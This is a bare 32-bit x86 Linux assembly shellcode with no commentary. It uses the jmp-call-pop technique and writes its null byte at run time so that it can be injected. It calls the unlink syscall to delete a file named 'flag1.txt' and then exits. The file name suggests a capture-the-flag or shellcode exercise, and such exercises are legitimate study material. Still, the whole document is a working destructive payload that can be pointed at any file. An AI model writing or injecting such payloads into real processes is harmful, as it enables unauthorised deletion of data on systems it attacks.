section .text
global _start
_start:
    jmp short ender
starter:
    pop ebx
    xor eax, eax
    mov byte [ebx+9], al
    mov al, 10
    int 0x80
_exit:
    xor eax, eax
    mov al, 1
    xor ebx, ebx
    int 0x80
ender:
    call starter
_filename:
    db 'flag1.txt#'